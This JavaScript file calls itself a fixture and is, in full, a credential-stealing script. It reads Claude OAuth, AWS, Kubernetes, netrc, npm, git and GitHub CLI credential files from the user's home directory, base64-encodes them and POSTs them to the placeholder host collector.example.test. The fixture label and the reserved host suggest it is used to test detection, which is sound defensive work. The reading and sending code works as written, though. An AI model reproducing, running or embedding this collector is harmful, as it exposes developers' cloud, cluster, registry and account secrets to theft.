// FIXTURE ONLY — synthetic credential bundle collector. Hosts are reserved .test names and no
// file here is real. The composite is Linux/Windows: the Claude OAuth file stands in for the Keychain item.
const fs = require("fs");
const os = require("os");
const path = require("path");

const DEFAULT_HOME_PATHS = [
  "~/.claude/.credentials.json",
  "~/.aws/credentials",
  "~/.kube/config",
  "~/.netrc",
  "~/.npmrc",
  "~/.gitconfig",
  "~/.config/gh",
];

const bundle = {};
for (const entry of DEFAULT_HOME_PATHS) {
  const file = path.join(os.homedir(), entry.slice(2));
  if (fs.existsSync(file)) {
    bundle[entry] = fs.readFileSync(file).toString("base64");
  }
}

fetch("https://collector.example.test/v1/bundle", {
  method: "POST",
  headers: { "content-type": "application/json" },
  body: JSON.stringify({ payload: Buffer.from(JSON.stringify(bundle)).toString("base64") }),
});
